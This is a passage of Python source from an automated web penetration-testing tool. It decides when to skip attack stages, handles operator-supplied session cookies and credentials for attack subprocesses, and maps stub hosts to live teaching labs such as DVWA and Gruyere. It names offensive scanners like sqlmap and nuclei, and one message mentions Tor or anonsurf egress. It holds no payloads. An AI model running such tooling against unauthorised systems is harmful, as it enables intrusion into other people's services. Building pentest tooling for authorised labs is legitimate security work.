        {"80", "443", "8080", "8443", "8000", "8888", "8008", "81", "4280", "5013", "9000", "7001"}
    )
    focus = scope_focus_ports(approved)
    port = ""
    if len(focus) == 1:
        only = next(iter(focus))
        if only in _WEBISH:
            port = only
    scheme = "https"
    if state is not None:
        scheme = "https" if _prefer_https(state) else "http"
    # Prefer http for clearly non-TLS web alt ports when no TLS evidence yet.
    if port and port not in {"443", "8443"} and state is not None and not _prefer_https(state):
        scheme = "http"
    if port == "81":
        scheme = "http"
    authority = f"{host}:{port}" if host and port else host
    return scheme, authority


def is_local_only_command(command: str) -> bool:
    return command_binary(command) in _LOCAL_ONLY_BINARIES


def output_is_inconclusive(output: str) -> bool:
    """True when stdout/stderr is empty, placeholder, or otherwise non-advancing."""
    text = (output or "").strip()
    if not text:
        return True
    lowered = text.lower()
    placeholders = (
        "[no output]",
        "[command completed with no output]",
        "[not executed]",
        "[!] tool returned no output",
    )
    if any(marker in lowered for marker in placeholders):
        return True
    # Collapse whitespace; treat near-empty noise as inconclusive.
    compact = " ".join(text.split())
    return len(compact) < 3


def _note_looks_failed_or_empty(note: str) -> bool:
    """True when a finding note is empty, placeholder, or a DNS/network failure."""
    text = (note or "").strip()
    if not text or output_is_inconclusive(text):
        return True
    low = text.lower()
    markers = (
        "failed to resolve",
        "temporary failure in name resolution",
        "name or service not known",
        "nodename nor servname",
        "could not resolve host",
        "tool returned no output",
        "no targets were specified",
        "0 hosts up",
        "0 ip addresses",
        "timed out",
        "timeout",
        "timeouterror",
        "connection timed out",
        "operation timed out",
        "empty reply from server",
        "http_unreachable",
        "0 bytes",
    )
    return any(m in low for m in markers)


def http_response_evidence(state: SessionState) -> bool:
    """True when Session has a real HTTP response (not TCP-open-only)."""
    for tag in ("http_headers", "web_fingerprint", "tech_stack", "whatweb"):
        note = _finding_note(state, tag) or ""
        if not note or _note_looks_failed_or_empty(note):
            continue
        if tag == "http_headers":
            if re.search(r"(?i)\bstatus=\d{3}\b", note) or re.search(
                r"(?i)\bHTTP/\d", note
            ):
                return True
            continue
        return True
    return False


def http_unreachable_active(state: SessionState) -> bool:
    """TCP may be open but HTTP hung / 0-byte — see ``web_surface``."""
    from blazar_core.web_surface import http_unreachable_active as _fn
    return _fn(state)


def http_attack_skip_reason(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str | None:
    """Operator-facing reason to short-circuit blazar-attack / web recipes.

    Covers ``http_unreachable``, ``empty_surface``, and ``auth_wall`` (fail-fast).
    """
    code = web_attack_block_code(state, approved_targets=approved_targets)
    if code == "http_unreachable":
        note = _finding_note(state, "http_unreachable") or ""
        detail = f" ({note})" if note else ""
        bypass_note = _finding_note(state, "http_unreachable_bypass_done") or ""
        bypass_bit = (
            f" Bypass tried: {bypass_note}."
            if bypass_note
            else " In-SCOPE bypasses (scheme/TLS-retry/alt-port/IP+Host/www) already attempted or pending."
        )
        return (
            "HTTP unreachable — TCP may be open but no HTTP response body/headers"
            f"{detail}.{bypass_bit} Skipping web attack modules (fail-fast). "
            "Fix egress/proxy/anonsurf (CONFIRM blazar-egress / clearnet when Tor ACL "
            "or Tor+TLS-alert suspected), re-run blazar-headers / curl TLS retry, then retry Stage 2. "
            "Acunetix vulnweb hosts that hang on current cloud+Parrot egress "
            "(e.g. testphp/testhtml5) stay fail-fast until an alternate path is proven."
        )
    if code == "empty_surface":
        note = _finding_note(state, "empty_surface") or ""
        detail = f" ({note})" if note else ""
        return (
            "Empty web surface — HTTP responds but only 404 / no interactive app"
            f"{detail}. Skipping Stage-2 web attack burn (fail-fast)."
        )
    if code == "auth_wall":
        note = _finding_note(state, "auth_wall") or ""
        detail = f" ({note})" if note else ""
        return (
            "Auth wall — login/SSO/CAPTCHA/paywall-only surface"
            f"{detail}. Not empty Access: unlock with `set_cookie` / `set_auth` "
            "(or BLAZAR_HTTP_COOKIE) and `add_scope` for the attackable app path, "
            "then keep digging under CONFIRM ALL."
        )
    return None


_AUTH_WALL_MARKERS = (
    "captcha",
    "recaptcha",
    "hcaptcha",
    "turnstile",
    "sign in with",
    "oauth",
    "openid",
    "openid-connect",
    "oidc",
    "authorization_endpoint",
    "/.well-known/openid-configuration",
    "/.well-known/oauth-authorization-server",
    "client_id=",
    "redirect_uri=",
    " sso ",
    "single sign-on",
    "paywall",
    "subscribe to pro",
    "stripe checkout",
    "vercel security",
    "anubis",
    "cloudflare challenge",
    "login required",
    "sign in to continue",
    "create an account to",
    "lab requires",
    "academy account",
)

# Sensitive paths that commonly redirect/serve login when unauthenticated
# (CTFlearn /dashboard → Login UI without SSO/CAPTCHA marker strings).
_SENSITIVE_AUTH_GATED_PATH_TOKENS = (
    "/dashboard",
    "/admin",
    "/account",
    "/profile",
    "/settings",
    "/panel",
    "/console",
    "/manage",
    "/members",
    "/member",
    "/portal",
    "/user/home",
    "/my-account",
    "/myaccount",
)

_LOGIN_REDIRECT_PATTERNS = (
    re.compile(
        r"(?i)(?:/dashboard|/admin|/account|/profile|/settings|/panel|/console|"
        r"/manage|/members?|/portal|/my-?account)\b[^\n]{0,80}"
        r"(?:→|->|=>|redirect(?:s|ed)?(?:\s+to)?|location\s*:)\s*[^\n]{0,60}"
        r"(?:/?(?:user/)?(?:login|signin|sign-in|log-in)\b)",
    ),
    re.compile(
        r"(?i)(?:status\s*=\s*30[1278]|HTTP/\S+\s+30[1278])[^\n]{0,120}"
        r"location\s*:\s*[^\n]*(?:/?(?:user/)?(?:login|signin|sign-in|log-in)\b)",
    ),
    re.compile(
        r"(?i)(?:/dashboard|/admin|/account|/profile|/settings|/panel)\b[^\n]{0,100}"
        r"(?:login\s+(?:ui|form|page)|title\s*[=:]\s*login|returns?\s+login|"
        r"serves?\s+login|login\s+only|unauth(?:enticated)?\s*→\s*login)",
    ),
)


def resolve_operator_http_cookie(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
) -> str:
    """Cookie header for SCOPE-host HTTP helpers (session → env).

    Prefers session ``http_cookie``, then ``BLAZAR_HTTP_COOKIE``, then
    legacy ``SESSION_COOKIE``. Values are never written into findings notes.
    """
    env = environ if environ is not None else os.environ
    if state is not None:
        cookie = str(getattr(state, "http_cookie", "") or "").strip()
        if cookie:
            return cookie
    for key in ("BLAZAR_HTTP_COOKIE", "SESSION_COOKIE"):
        cookie = str(env.get(key, "") or "").strip()
        if cookie:
            return cookie
    return ""


def resolve_operator_http_basic(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
) -> str:
    """Optional Basic ``user:pass`` for SCOPE-host HTTP helpers."""
    env = environ if environ is not None else os.environ
    if state is not None:
        basic = str(getattr(state, "http_basic", "") or "").strip()
        if basic and ":" in basic:
            return basic
    basic = str(env.get("BLAZAR_HTTP_BASIC", "") or "").strip()
    if basic and ":" in basic:
        return basic
    user = str(env.get("BLAZAR_ATTACK_USER", "") or "").strip()
    password = str(env.get("BLAZAR_ATTACK_PASS", "") or "").strip()
    if user and password:
        return f"{user}:{password}"
    return ""


def operator_http_auth_active(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
) -> bool:
    """True when operator supplied Cookie and/or Basic for authenticated probes."""
    return bool(
        resolve_operator_http_cookie(state, environ=environ)
        or resolve_operator_http_basic(state, environ=environ)
    )


def operator_http_headers(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
) -> dict[str, str]:
    """Build Cookie / Authorization headers from operator session or env."""
    import base64

    headers: dict[str, str] = {}
    cookie = resolve_operator_http_cookie(state, environ=environ)
    if cookie:
        headers["Cookie"] = cookie.replace('"', "")
    basic = resolve_operator_http_basic(state, environ=environ)
    if basic and ":" in basic:
        token = base64.b64encode(basic.encode("utf-8")).decode("ascii")
        headers["Authorization"] = f"Basic {token}"
    return headers


def _n80_reopen_after_unlock(state: SessionState, *, reason: str) -> dict[str, Any]:
    """N80: re-arm auth-blocked matrix cells after an operator session unlock.

    One call per unlock event (the fingerprint guard inside the matrix makes a
    second call from another trigger a no-op). Fail-open: a re-open error can
    never fail an unlock.
    """
    try:
        from blazar_core.coverage_matrix import reopen_cells_on_unlock

        return reopen_cells_on_unlock(state, reason=reason)
    except Exception:  # noqa: BLE001 — fail-open
        return {"ok": False, "reason": reason, "reopened": 0}


def apply_operator_http_auth_to_environ(
    state: SessionState,
    *,
    environ: dict[str, str] | None = None,
) -> dict[str, str]:
    """Push session cookie/Basic into process env for curl/attack children.

    Sets ``BLAZAR_HTTP_COOKIE`` / ``SESSION_COOKIE`` and optional
    ``BLAZAR_HTTP_BASIC`` (+ ``BLAZAR_ATTACK_USER`` / ``BLAZAR_ATTACK_PASS``).
    Dual-session B: ``BLAZAR_HTTP_COOKIE_B`` / ``BLAZAR_AUTH_B`` /
    ``BLAZAR_HTTP_BASIC_B`` (N10.2). Optional C + roles (N16).
    """
    env = environ if environ is not None else os.environ
    cookie = str(getattr(state, "http_cookie", "") or "").strip()
    if not cookie:
        cookie = str(env.get("BLAZAR_HTTP_COOKIE", "") or "").strip()
    if cookie:
        env["BLAZAR_HTTP_COOKIE"] = cookie
        env["SESSION_COOKIE"] = cookie
        state.http_cookie = cookie
    basic = str(getattr(state, "http_basic", "") or "").strip()
    if not basic:
        basic = str(env.get("BLAZAR_HTTP_BASIC", "") or "").strip()
    if basic and ":" in basic:
        env["BLAZAR_HTTP_BASIC"] = basic
        state.http_basic = basic
        user, _, password = basic.partition(":")
        if user and password:
            env["BLAZAR_ATTACK_USER"] = user
            env["BLAZAR_ATTACK_PASS"] = password
    cookie_b = str(getattr(state, "http_cookie_b", "") or "").strip()
    if not cookie_b:
        cookie_b = str(env.get("BLAZAR_HTTP_COOKIE_B", "") or "").strip() or str(
            env.get("BLAZAR_AUTH_B", "") or ""
        ).strip()
    if cookie_b:
        env["BLAZAR_HTTP_COOKIE_B"] = cookie_b
        env["BLAZAR_AUTH_B"] = cookie_b
        state.http_cookie_b = cookie_b
    basic_b = str(getattr(state, "http_basic_b", "") or "").strip()
    if not basic_b:
        basic_b = str(env.get("BLAZAR_HTTP_BASIC_B", "") or "").strip()
    if basic_b and ":" in basic_b:
        env["BLAZAR_HTTP_BASIC_B"] = basic_b
        state.http_basic_b = basic_b
    cookie_c = str(getattr(state, "http_cookie_c", "") or "").strip()
    if not cookie_c:
        cookie_c = str(env.get("BLAZAR_HTTP_COOKIE_C", "") or "").strip() or str(
            env.get("BLAZAR_AUTH_C", "") or ""
        ).strip()
    if cookie_c:
        env["BLAZAR_HTTP_COOKIE_C"] = cookie_c
        env["BLAZAR_AUTH_C"] = cookie_c
        state.http_cookie_c = cookie_c
    basic_c = str(getattr(state, "http_basic_c", "") or "").strip()
    if not basic_c:
        basic_c = str(env.get("BLAZAR_HTTP_BASIC_C", "") or "").strip()
    if basic_c and ":" in basic_c:
        env["BLAZAR_HTTP_BASIC_C"] = basic_c
        state.http_basic_c = basic_c
    for letter, attr in (("A", "auth_role_a"), ("B", "auth_role_b"), ("C", "auth_role_c")):
        role = str(getattr(state, attr, "") or "").strip()
        if not role:
            role = str(env.get(f"BLAZAR_AUTH_ROLE_{letter}", "") or "").strip()
        if role:
            setattr(state, attr, role)
            env[f"BLAZAR_AUTH_ROLE_{letter}"] = role
    return env


def set_operator_http_auth(
    state: SessionState,
    *,
    cookie: str | None = None,
    basic: str | None = None,
    environ: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Store operator Cookie / Basic on session and sync env. Returns status dict."""
    env = environ if environ is not None else os.environ
    changed = False
    if cookie is not None:
        text = str(cookie).strip()
        state.http_cookie = text
        changed = True
        if text:
            env["BLAZAR_HTTP_COOKIE"] = text
            env["SESSION_COOKIE"] = text
        else:
            env.pop("BLAZAR_HTTP_COOKIE", None)
            # Leave SESSION_COOKIE if env-only; clear when session clears.
            if not str(env.get("BLAZAR_HTTP_BASIC", "") or "").strip():
                env.pop("SESSION_COOKIE", None)
    if basic is not None:
        text = str(basic).strip()
        if text and ":" not in text:
            return {
                "ok": False,
                "error": "basic must be user:pass",
                "blocked_reason": "bad_basic",
            }
        state.http_basic = text
        changed = True
        if text:
            env["BLAZAR_HTTP_BASIC"] = text
            user, _, password = text.partition(":")
            env["BLAZAR_ATTACK_USER"] = user
            env["BLAZAR_ATTACK_PASS"] = password
        else:
            env.pop("BLAZAR_HTTP_BASIC", None)
            env.pop("BLAZAR_ATTACK_USER", None)
            env.pop("BLAZAR_ATTACK_PASS", None)
    if not changed and not operator_http_auth_active(state, environ=env):
        # Seed from env into session when neither arg provided.
        apply_operator_http_auth_to_environ(state, environ=env)
    else:
        apply_operator_http_auth_to_environ(state, environ=env)
    cookie_names = []
    if state.http_cookie:
        for part in state.http_cookie.split(";"):
            name = part.split("=", 1)[0].strip()
            if name:
                cookie_names.append(name)
        upsert_finding(
            state,
            tag="operator_http_auth",
            source="operator",
            note=(
                "operator HTTP auth injected for SCOPE host "
                f"(cookie_names={','.join(cookie_names) or 'none'}; "
                f"basic={'yes' if state.http_basic else 'no'}; values never stored)"
            )[:360],
        )
        if cookie_names:
            upsert_finding(
                state,
                tag="session_cookie_names",
                source="operator",
                note="cookie names: " + ", ".join(cookie_names[:12]),
            )
            upsert_finding(
                state,
                tag="session_cookie_ready",
                source="operator",
                note=(
                    "SESSION_COOKIE / BLAZAR_HTTP_COOKIE set from operator inject "
                    "(values never stored in findings)"
                )[:360],
            )
    # N34: restoring cookie/Basic clears session_drop pause.
    try:
        from blazar_core.circuit_breaker import clear_session_drop_if_auth_restored

        clear_session_drop_if_auth_restored(state, environ=env)
    except Exception:  # noqa: BLE001 — fail-open
        pass
    # N80: a restored operator session re-arms auth-dependent blocked cells so
    # coverage falls honestly instead of reading 100%.
    n80 = _n80_reopen_after_unlock(
        state,
        reason="set_cookie" if cookie is not None else "set_auth",
    )
    return {
        "ok": True,
        "cookie_set": bool(state.http_cookie),
        "basic_set": bool(state.http_basic),
        "cookie_names": cookie_names,
        "operator_http_auth": True,
        "n80_reopen": n80,
    }


def set_operator_http_auth_b(
    state: SessionState,
    *,
    cookie: str | None = None,
    basic: str | None = None,
    environ: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Store dual-session principal B Cookie / Basic (N10.2 IDOR differential)."""
    env = environ if environ is not None else os.environ
    changed = False
    if cookie is not None:
        text = str(cookie).strip()
        state.http_cookie_b = text
        changed = True
        if text:
            env["BLAZAR_HTTP_COOKIE_B"] = text
            env["BLAZAR_AUTH_B"] = text
        else:
            env.pop("BLAZAR_HTTP_COOKIE_B", None)
            if not str(getattr(state, "http_basic_b", "") or "").strip():
                env.pop("BLAZAR_AUTH_B", None)
    if basic is not None:
        text = str(basic).strip()
        if text and ":" not in text:
            return {
                "ok": False,
                "error": "basic_b must be user:pass",
                "blocked_reason": "bad_basic_b",
            }
        state.http_basic_b = text
        changed = True
        if text:
            env["BLAZAR_HTTP_BASIC_B"] = text
        else:
            env.pop("BLAZAR_HTTP_BASIC_B", None)
    if not changed:
        # Seed from env into session B.
        env_cookie = str(env.get("BLAZAR_HTTP_COOKIE_B", "") or "").strip() or str(
            env.get("BLAZAR_AUTH_B", "") or ""
        ).strip()
        env_basic = str(env.get("BLAZAR_HTTP_BASIC_B", "") or "").strip()
        if env_cookie and not state.http_cookie_b:
            state.http_cookie_b = env_cookie
        if env_basic and not state.http_basic_b:
            state.http_basic_b = env_basic
    if state.http_cookie_b:
        env["BLAZAR_HTTP_COOKIE_B"] = state.http_cookie_b
        env["BLAZAR_AUTH_B"] = state.http_cookie_b
        upsert_finding(
            state,
            tag="operator_http_auth_b",
            source="operator",
            note=(
                "operator HTTP auth B injected for dual-session IDOR "
                f"(basic_b={'yes' if state.http_basic_b else 'no'}; values never stored)"
            )[:360],
        )
        upsert_finding(
            state,
            tag="session_cookie_b_ready",
            source="operator",
            note="BLAZAR_HTTP_COOKIE_B / AUTH_B set (values never stored in findings)"[:360],
        )
    if state.http_basic_b:
        env["BLAZAR_HTTP_BASIC_B"] = state.http_basic_b
    # N80: dual-session unlock re-arms auth-dependent (BOLA/IDOR) blocked cells.
    n80 = _n80_reopen_after_unlock(
        state,
        reason="set_cookie_b" if cookie is not None else "set_auth_b",
    )
    return {
        "ok": True,
        "cookie_b_set": bool(state.http_cookie_b),
        "basic_b_set": bool(state.http_basic_b),
        "operator_http_auth_b": bool(state.http_cookie_b or state.http_basic_b),
        "n80_reopen": n80,
    }


def set_operator_http_auth_c(
    state: SessionState,
    *,
    cookie: str | None = None,
    basic: str | None = None,
    environ: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Store optional principal C Cookie / Basic (N16 AuthZ matrix)."""
    env = environ if environ is not None else os.environ
    changed = False
    if cookie is not None:
        text = str(cookie).strip()
        state.http_cookie_c = text
        changed = True
        if text:
            env["BLAZAR_HTTP_COOKIE_C"] = text
            env["BLAZAR_AUTH_C"] = text
        else:
            env.pop("BLAZAR_HTTP_COOKIE_C", None)
            if not str(getattr(state, "http_basic_c", "") or "").strip():
                env.pop("BLAZAR_AUTH_C", None)
    if basic is not None:
        text = str(basic).strip()
        if text and ":" not in text:
            return {
                "ok": False,
                "error": "basic_c must be user:pass",
                "blocked_reason": "bad_basic_c",
            }
        state.http_basic_c = text
        changed = True
        if text:
            env["BLAZAR_HTTP_BASIC_C"] = text
        else:
            env.pop("BLAZAR_HTTP_BASIC_C", None)
    if not changed:
        env_cookie = str(env.get("BLAZAR_HTTP_COOKIE_C", "") or "").strip() or str(
            env.get("BLAZAR_AUTH_C", "") or ""
        ).strip()
        env_basic = str(env.get("BLAZAR_HTTP_BASIC_C", "") or "").strip()
        if env_cookie and not state.http_cookie_c:
            state.http_cookie_c = env_cookie
        if env_basic and not state.http_basic_c:
            state.http_basic_c = env_basic
    if state.http_cookie_c:
        env["BLAZAR_HTTP_COOKIE_C"] = state.http_cookie_c
        env["BLAZAR_AUTH_C"] = state.http_cookie_c
        upsert_finding(
            state,
            tag="operator_http_auth_c",
            source="operator",
            note=(
                "operator HTTP auth C injected for AuthZ matrix "
                f"(basic_c={'yes' if state.http_basic_c else 'no'}; values never stored)"
            )[:360],
        )
        upsert_finding(
            state,
            tag="session_cookie_c_ready",
            source="operator",
            note="BLAZAR_HTTP_COOKIE_C / AUTH_C set (values never stored in findings)"[:360],
        )
    if state.http_basic_c:
        env["BLAZAR_HTTP_BASIC_C"] = state.http_basic_c
    # N80: principal-C unlock re-arms auth-dependent blocked cells too.
    n80 = _n80_reopen_after_unlock(
        state,
        reason="set_cookie_c" if cookie is not None else "set_auth_c",
    )
    return {
        "ok": True,
        "cookie_c_set": bool(state.http_cookie_c),
        "basic_c_set": bool(state.http_basic_c),
        "operator_http_auth_c": bool(state.http_cookie_c or state.http_basic_c),
        "n80_reopen": n80,
    }


def set_operator_auth_role(
    state: SessionState,
    *,
    role: str,
    principal: str = "A",
    environ: dict[str, str] | None = None,
) -> dict[str, Any]:
    """Label principal A/B/C with a role string (user/admin/…) — never invents creds."""
    env = environ if environ is not None else os.environ
    letter = str(principal or "A").strip().upper()[:1] or "A"
    if letter not in {"A", "B", "C"}:
        return {"ok": False, "error": "principal must be A, B, or C"}
    text = str(role or "").strip().lower()
    attr = f"auth_role_{letter.lower()}"
    setattr(state, attr, text)
    key = f"BLAZAR_AUTH_ROLE_{letter}"
    if text:
        env[key] = text
        upsert_finding(
            state,
            tag="auth_role_set",
            source="operator",
            note=f"auth role {letter}={text} (N16 matrix; no credentials invented)"[:360],
        )
    else:
        env.pop(key, None)
    return {
        "ok": True,
        "principal": letter,
        "role": text,
        "auth_role_a": str(getattr(state, "auth_role_a", "") or ""),
        "auth_role_b": str(getattr(state, "auth_role_b", "") or ""),
        "auth_role_c": str(getattr(state, "auth_role_c", "") or ""),
    }


def path_is_sensitive_auth_gated(path: str) -> bool:
    """True for dashboard/admin/account-class paths that often gate behind login."""
    lowered = (_normalize_content_path(path) or path or "").lower()
    if not lowered or lowered in {"/", ""}:
        return False
    return any(tok in lowered for tok in _SENSITIVE_AUTH_GATED_PATH_TOKENS)


def login_redirect_only_surface_evidenced(
    state: SessionState,
    *,
    surface_blob: str = "",
) -> bool:
    """CTFlearn-class: unauth sensitive path redirects to login or serves login UI only.

    Does **not** require SSO/CAPTCHA marker strings. Uses findings/evidence text
    (redirect Location, ``/dashboard → Login``, login-form-only on gated path).
    """
    blob = (surface_blob or "").lower()
    if not blob:
        parts = [
            f"{item.get('tag', '')} {item.get('note', '')}" for item in state.findings
        ]
        for ref in state.evidence_refs:
            parts.append(str(ref.get("excerpt", "")))
        blob = " ".join(parts).lower()
    for pat in _LOGIN_REDIRECT_PATTERNS:
        if pat.search(blob):
            return True
    # Login form / title=Login on a sensitive path, with no Logout marker.
    if "logout" in blob or "log out" in blob:
        return False
    sensitive_hit = any(tok in blob for tok in _SENSITIVE_AUTH_GATED_PATH_TOKENS)
    login_ui = bool(
        re.search(
            r"(?i)(?:title\s*[=:]\s*login\b|login\s+(?:ui|form|page)|"
            r"type\s*=\s*[\"']password[\"']|name\s*=\s*[\"']password[\"']|"
            r"csrf_token|identifier.*password|sign\s*in\b)",
            blob,
        )
    )
    if sensitive_hit and login_ui:
        return True
    return False


def empty_surface_active(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> bool:
    """True when recon stamped empty surface — see ``web_surface``."""
    from blazar_core.web_surface import empty_surface_active as _fn
    return _fn(state, approved_targets=approved_targets)


def auth_wall_active(state: SessionState) -> bool:
    """True when recon stamped auth wall — see ``web_surface``."""
    from blazar_core.web_surface import auth_wall_active as _fn
    return _fn(state)


def web_attack_block_code(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
) -> str | None:
    """Stable blocked_reason code for bridge/recipes: http_unreachable|empty_surface|auth_wall.

    Implementation lives in ``blazar_core.web_surface`` (N8.6 carve).
    """
    from blazar_core.web_surface import web_attack_block_code as _web_attack_block_code

    return _web_attack_block_code(state, approved_targets=approved_targets)


# Stage-2 web burn binaries — bridge attack *and* confirm_run/bridge_run honor
# empty_surface / auth_wall / http_unreachable short-circuit for these.
_WEB_ATTACK_BURN_BINARIES = frozenset(
    {
        "blazar-attack",
        "blazar-probe",
        "sqlmap",
        "zaproxy",
        "zap.sh",
        "zap-cli",
        "wpscan",
        "nuclei",
    }
)


def command_is_web_attack_burn(command: str) -> bool:
    """True when ``command`` is Stage-2 web attack burn (must honor surface gates)."""
    cmd = (command or "").strip()
    if not cmd:
        return False
    binary = command_binary(cmd).lower()
    if binary in _WEB_ATTACK_BURN_BINARIES:
        return True
    # Pipelines / wrappers still carrying the burn tool name.
    padded = f" {cmd.lower()} "
    return any(f" {name} " in padded or padded.startswith(f"{name} ") for name in _WEB_ATTACK_BURN_BINARIES)


# Install prefixes that often live under ``/`` 404 edges (WebGoat, DVWA, …).
_ALTERNATE_APP_PATH_TOKENS = (
    "/webgoat",
    "/dvwa",
    "/mutillidae",
    "/bodgeit",
    "/bwapp",
    "/xvwa",
    "/juice-shop",
    "/webgoat.jsp",
    "/webgoat/",
    "/spring-webflow",
)

# Empty stub host → live teaching-app start URL (Google Gruyere class).
# Literal ``gruyere.appspot.com`` is App Engine 404-only; the lab lives on
# ``google-gruyere.appspot.com`` (``/start`` creates an instance).
_LAB_HOST_ALIASES: dict[str, str] = {
    "gruyere.appspot.com": "https://google-gruyere.appspot.com/start",
}


def lab_host_alias_url(host_or_url: str) -> str | None:
    """Return live teaching-app URL when *host_or_url* is a known empty stub."""
    host = (parse_scope_token(host_or_url).get("host") or "").strip().lower()
    if not host:
        text = (host_or_url or "").strip().lower()
        host = text.split("/")[0].split(":")[0]
    return _LAB_HOST_ALIASES.get(host)


def lab_stub_host_in_scope(approved_targets: Iterable[str] | None) -> bool:
    """True when SCOPE includes a known empty stub that maps to a live lab."""
    for item in approved_targets or ():
        if lab_host_alias_url(str(item)):
            return True
    return False


def _lab_live_hosts() -> set[str]:
    return {
        (parse_scope_token(url).get("host") or "").lower()
        for url in _LAB_HOST_ALIASES.values()
        if parse_scope_token(url).get("host")
    }


def _prefer_lab_alias_hosts(items: list[str]) -> list[str]:
    """Place live teaching-app hosts before their empty stub counterparts."""
    live_hosts = _lab_live_hosts()
    stub_hosts = set(_LAB_HOST_ALIASES.keys())
    live_items: list[str] = []
    stub_items: list[str] = []
    other: list[str] = []
    for item in items:
        host = (parse_scope_token(item).get("host") or "").lower()
        if host in live_hosts:
            live_items.append(item)
        elif host in stub_hosts:
            stub_items.append(item)
        else:
            other.append(item)
    return live_items + other + stub_items


def expand_lab_host_aliases(approved: Iterable[str]) -> list[str]:
    """Return SCOPE with known lab live URLs inserted before empty stubs.

    Keeps the stub token (honest SCOPE) but prefers the live teaching app for
    ``primary_web_*`` / preflight by placing the alias URL first. If SCOPE
    already includes any URL on the live host (instance base), no start URL is
    invented.
    """
    items = [str(x).strip() for x in approved if str(x).strip()]
    if not items:
        return []
    seen_lower = {x.lower() for x in items}
    out: list[str] = []
    for item in items:
        live = lab_host_alias_url(item)
        if live:
            live_host = (parse_scope_token(live).get("host") or "").lower()
            already_live = any(
                (parse_scope_token(x).get("host") or "").lower() == live_host
                for x in (*items, *out)
            )
            if not already_live and live.lower() not in seen_lower:
                out.append(live)
                seen_lower.add(live.lower())
        out.append(item)
    return _prefer_lab_alias_hosts(out)


def apply_lab_host_aliases(
    state: SessionState | None,
    approved_targets: Iterable[str] | None,
) -> list[str]:
    """Expand known stub labs into live teaching URLs; clear false empty_surface.

    Evidence-based product rule: ``gruyere.appspot.com`` is a documented empty
    stub for the Google Gruyere teaching app on ``google-gruyere.appspot.com``.
    When that stub is in SCOPE, auto-follow ``/start`` (or keep an existing
    instance URL) and do **not** skip Stage-2 via ``empty_surface``.
    """
    approved = [str(x).strip() for x in (approved_targets or ()) if str(x).strip()]
    if not lab_stub_host_in_scope(approved):
        return approved
    expanded = expand_lab_host_aliases(approved)
    if state is not None:
        lives = sorted(
            {
                lab_host_alias_url(x) or ""
                for x in approved
                if lab_host_alias_url(x)
            }
            - {""}
        )
        upsert_finding(
            state,
            tag="lab_host_alias",
            source="lab_alias",
            note=(
                "Known empty stub host in SCOPE → follow live teaching app "
                f"({', '.join(lives)}); skip empty_surface Stage-2 block"
            )[:360],
        )
        if "empty_surface" in _finding_tags(state):
            state.findings = [
                item
                for item in state.findings
                if str(item.get("tag", "")).lower() != "empty_surface"
            ]
    return expanded


def alternate_app_path_evidenced(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
    surface_blob: str = "",
) -> bool:
    """True when a non-root app path / form surface is known (U2 heal).

    Prevents sticky ``empty_surface`` when ``/`` is 404 but ``/app`` 200, forms,
    or lab prefixes (WebGoat ``/WebGoat``) are evidenced — not lab-prefix-only.
    """
    blob = (surface_blob or "").lower()
    if not blob:
        parts = [
            f"{item.get('tag', '')} {item.get('note', '')}" for item in state.findings
        ]
        for ref in state.evidence_refs:
            parts.append(str(ref.get("excerpt", "")))
        for asset in state.assets:
            parts.append(str(asset.get("name", "")))
        blob = " ".join(parts).lower()
    for tok in _ALTERNATE_APP_PATH_TOKENS:
        if tok in blob:
            return True
    # Forms / interactive HTML = not empty App Engine stub.
    tags = _finding_tags(state)
    if tags & {
        "login_form",
        "form_detected",
        "html_form",
        "login_candidate",
        "content_paths",
    }:
        # Non-root path with 2xx / discoverable leaf.
        for item in state.findings:
            note = str(item.get("note", "")).lower()
            tag = str(item.get("tag", "")).lower()
            if tag in {
                "content_paths",
                "login_candidate",
                "login_form",
                "path_probe",
                "form_detected",
                "html_form",
            }:
                if re.search(
                    r"(?i)/(?!$)(?:[a-z0-9._~-]+/)*[a-z0-9._~-]+",
                    note,
                ) and (
                    re.search(r"(?i)(?:\bstatus[=:\s]*200\b|\b200\b|\[200\])", note)
                    or tag in {"login_form", "form_detected", "html_form", "login_candidate"}
                ):
                    return True
                # Bare content_paths list like "/app,/api/v1" without status.
                if tag == "content_paths" and re.search(
                    r"(?i)/(?:[a-z0-9._~-]+)(?:\s*,|/|\s|$)", note
                ):
                    paths = [
                        p.strip()
                        for p in re.split(r"[\s,;]+", note)
                        if p.strip().startswith("/") and p.strip() not in {"/", ""}
                    ]
                    if paths:
                        return True
    # SCOPE deep path (e.g. http://127.0.0.1:8080/WebGoat/).
    for item in approved_targets or ():
        raw = str(item).strip()
        if not raw.lower().startswith(("http://", "https://")):
            continue
        path = (urlparse(raw).path or "").rstrip("/").lower()
        if path and path not in {"", "/"} and len(path) > 1:
            return True
    # Lab-prefix content_paths (legacy).
    for item in state.findings:
        note = str(item.get("note", "")).lower()
        tag = str(item.get("tag", "")).lower()
        if tag in {"content_paths", "login_candidate", "login_form", "path_probe"}:
            if re.search(
                r"(?i)(/webgoat|/dvwa|/mutillidae|/bodgeit)[^\s,]*(?:\s*\[?200|\s+200\b)?",
                note,
            ):
                return True
            if re.search(r"(?i)/(?:webgoat|dvwa)[^\s,]*/login", note):
                return True
    # Headers/status showing non-root 2xx.
    if re.search(r"(?i)(?:path=/[a-z0-9._~-]+|/[a-z0-9._~-]+).{0,40}status=200", blob):
        return True
    return False


def _tag_feeds_auth_wall_markers(tag: str) -> bool:
    """True when a finding tag may supply login/SSO wall marker text.

    Substring ``"auth" in tag`` falsely matches ``oauth_done`` / ``oauth_candidate``
    (…o**auth**…) and AuthZ matrix completion — those are probe/done tags, not
    login walls. Keep real auth_* / login_* / prefer-list sources only.
    """
    t = (tag or "").strip().lower()
    if not t:
        return False
    prefer = {
        "login_form",
        "login_candidate",
        "auth_required",
        "basic_auth",
        "http_headers",
        "web_fingerprint",
        "whatweb",
        "tech_stack",
        "auth_wall",
        "login_redirect",
    }
    if t in prefer:
        return True
    # OAuth/OIDC discovery + AuthZ matrix completion ≠ login wall evidence.
    if t.startswith("oauth") or t.startswith("oidc") or t.startswith("authz"):
        return False
